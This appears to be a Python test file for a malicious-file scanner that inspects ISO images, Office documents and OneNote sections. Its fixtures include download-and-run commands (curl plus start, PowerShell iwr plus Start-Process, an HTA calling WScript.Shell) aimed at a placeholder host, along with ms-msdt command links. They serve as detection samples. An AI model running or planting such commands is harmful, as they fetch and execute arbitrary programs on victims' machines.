"""Disk images, Office files that pull things in, OneNote sections and virtual disks (script-inspection-v1)."""
import logging
import unittest
from unittest import mock

from scripts.file_samples import container_samples, docx, iso, onenote, shortcut, zipped
from services import format_inspectors as fi
from services.archive_directory import archive_apps, archive_observations
from services.report_i18n import translate
from services.script_inspectors import inspect_onenote

LURE = shortcut(r'C:\Windows\System32\cmd.exe', '/c curl -o a.exe http://example.invalid/a.exe & start a.exe')


def titles(result):
    return [f['title'] for f in result['findings']]


class DiskImageTests(unittest.TestCase):
    def test_lists_and_reads_members(self):
        image = iso([('Fatura.pdf.lnk', LURE), ('Oku.txt', b'merhaba')])
        listing = archive_observations(image, 'iso')
        self.assertIsNone(listing.get('error'))
        self.assertEqual([f['name'] for f in listing['files'] if f['name'] != '.'], ['FATURA.PDF.LNK', 'OKU.TXT'])  # plain ISO 9660 names are upper case
        members = archive_apps(image, 'iso')
        self.assertEqual([m['name'] for m in members['scripts']], ['FATURA.PDF.LNK'])
        self.assertEqual(members['scripts'][0]['inspection']['row']['result'], 'Downloads and runs')

    def test_disk_image_wording(self):
        result = fi.inspect_archive(['Kargo_Takip.exe'], kind='iso')
        self.assertEqual(titles(result), ['The disk image hides a program'])
        disguised = fi.inspect_archive(['Fatura.pdf.exe'], kind='iso')
        self.assertEqual(titles(disguised), ['The disk image hides a program dressed as a document'])
        self.assertEqual(titles(fi.inspect_archive(['Kargo_Takip.exe'], kind='zip')), ['The archive hides a program'])

    def test_script_findings_and_links_join_the_archive(self):
        from services.script_inspectors import inspect_shortcut
        scripts = [{'name': 'Fatura.pdf.lnk', 'inspection': inspect_shortcut(LURE)}]
        result = fi.inspect_archive(['Fatura.pdf.lnk'], scripts=scripts, kind='zip')
        self.assertIn('It downloads and runs a program', titles(result))
        self.assertEqual(result['urls'], ['http://example.invalid/a.exe'])
        self.assertEqual(result['facts']['scripts'][0]['row'], 'Downloads and runs')

    def test_a_risky_script_deeper_inside_is_reported_alone(self):
        from services.script_inspectors import inspect_script
        inner = inspect_script(b'iwr http://example.invalid/x.exe -OutFile x.exe; Start-Process x.exe', 'js')
        result = fi.inspect_archive(['src/app/run.js'], scripts=[{'name': 'src/app/run.js', 'inspection': inner}])
        self.assertEqual(titles(result), ['It downloads and runs a program'])
        self.assertEqual(result['row']['result'], 'Script')
        harmless = inspect_script(b'console.log(1)', 'js')
        self.assertIsNone(fi.inspect_archive(['src/app/run.js'], scripts=[{'name': 'src/app/run.js', 'inspection': harmless}]))

    def test_zip_with_a_shortcut_is_read(self):
        members = archive_apps(zipped([('Fatura.pdf.lnk', LURE)]), 'zip')
        self.assertEqual(members['scripts'][0]['inspection']['format'], 'shortcut')


class OfficeTests(unittest.TestCase):
    def test_remote_template(self):
        found = fi.office_remote(docx('x', 'https://www.example.com/', template='http://example.invalid/t.dotm'))
        self.assertEqual(found, {'templates': ['http://example.invalid/t.dotm'], 'objects': [], 'commands': []})
        result = fi.inspect_office_macros(docx('x', 'https://www.example.com/', template='http://example.invalid/t.dotm'), 'x.docx')
        self.assertEqual(titles(result), ['It loads a template from the internet'])
        self.assertIn('example.invalid', result['findings'][0]['detail'])
        self.assertEqual(result['urls'], ['http://example.invalid/t.dotm'])
        self.assertTrue(result['raises_review'])

    def test_network_share_template(self):
        result = fi.inspect_office_macros(docx('x', 'https://www.example.com/', template='\\\\example.invalid\\share\\t.dotm'), 'x.docx')
        self.assertEqual(titles(result), ['It loads a template from the internet'])
        self.assertEqual(result['urls'], [])

    def test_command_links(self):
        hyperlink = fi.inspect_office_macros(docx('x', 'ms-msdt:/id PCWDiagnostic /skip force'), 'x.docx')
        self.assertEqual(titles(hyperlink), ['It contains a command link'])
        self.assertIn('“ms-msdt:”', hyperlink['findings'][0]['detail'])
        field = fi.inspect_office_macros(docx('x', 'https://www.example.com/', field='HYPERLINK "search-ms:query=x"'), 'x.docx')
        self.assertIn('“search-ms:”', field['findings'][0]['detail'])

    def test_ordinary_document(self):
        result = fi.inspect_office_macros(docx('Aylık rapor', 'https://www.tcmb.gov.tr/'), 'x.docx')
        self.assertEqual(result['findings'], [])
        self.assertFalse(result['raises_review'])
        word = fi.inspect_office_macros(docx('x', 'ms-word:ofe|u|https://example.sharepoint.com/a.docx'), 'x.docx')
        self.assertEqual(word['findings'], [])  # SharePoint's own open-in-Word links

    def test_plain_text_mentioning_search_is_not_a_link(self):
        self.assertEqual(fi.office_remote(docx('search: fatura ms-msdt: notes', 'https://www.example.com/'))['commands'], [])


class OneNoteTests(unittest.TestCase):
    def test_hidden_program(self):
        result = inspect_onenote(onenote([('Goruntule.bat', b'@echo off\r\nstart notepad\r\n')]))
        self.assertEqual(titles(result), ['The notebook hides a program'])
        self.assertIn('“Goruntule.bat”', result['findings'][0]['detail'])
        exe = inspect_onenote(onenote([('a', b'MZ' + b'\0' * 62)]))
        self.assertTrue(exe['raises_review'])

    def test_hidden_script_is_read(self):
        result = inspect_onenote(onenote([('x.hta', b'<script>new ActiveXObject("WScript.Shell").Run("iwr http://example.invalid/a")</script>')]))
        self.assertIn('It downloads and runs a program', titles(result))
        self.assertEqual(result['urls'], ['http://example.invalid/a'])

    def test_pictures_and_page_text_are_fine(self):
        result = inspect_onenote(onenote([('foto.png', b'\x89PNG\r\n\x1a\n' + b'\0' * 64)], text='Kurulum icin setup.exe calistir'))
        self.assertFalse(result['raises_review'])
        self.assertEqual(titles(result), ['It has attachments'])
        self.assertEqual(result['row']['result'], 'No programs')


class PipelineTests(unittest.TestCase):
    def test_harmless_samples_get_the_expected_verdicts(self):
        logging.disable(logging.ERROR)
        from services.file_deep_analyzer import FileDeepAnalyzer
        from services.file_report_view import plain_file_report
        analyzer = FileDeepAnalyzer()
        link_check = {'status': 'checked', 'checked': 1, 'sites': 1, 'listed': [], 'lookalikes': []}
        try:
            with mock.patch('services.file_links.check_links', return_value=link_check):
                for name, content, expected in container_samples():
                    with self.subTest(name=name):
                        report = analyzer.comprehensive_analysis(content, name)
                        # Without the malware library and antivirus here, clean files read "unknown".
                        self.assertIn(report['verdict'], expected)
                        plain = plain_file_report(report)
                        for text in [r['title'] for r in plain['reasons']] + [r['detail'] for r in plain['reasons']] + plain['actions'] \
                                + [c['name'] for c in plain['checks']] + [c['result'] for c in plain['checks']]:
                            if text not in ('Program', 'ISO', 'ONE', 'VHD', 'DOCX') and not text[:1].isdigit():
                                self.assertNotEqual(translate(text, 'tr'), text, text)
        finally:
            logging.disable(logging.NOTSET)

    def test_file_types(self):
        from services.file_deep_analyzer import FileDeepAnalyzer
        detect = FileDeepAnalyzer().detect_file_type
        self.assertEqual(detect(iso([('a.txt', b'x')]), 'a.img')['actual_type'], 'iso')
        self.assertTrue(detect(iso([('a.txt', b'x')]), 'a.iso')['is_archive'])
        self.assertTrue(detect(iso([('a.txt', b'x')]), 'a.pdf')['is_spoofed'])
        self.assertEqual(detect(onenote([]), 'a.one')['actual_type'], 'one')
        self.assertEqual(detect(b'vhdxfile' + b'\0' * 100, 'a.vhdx')['actual_type'], 'vhd')


if __name__ == '__main__':
    unittest.main()
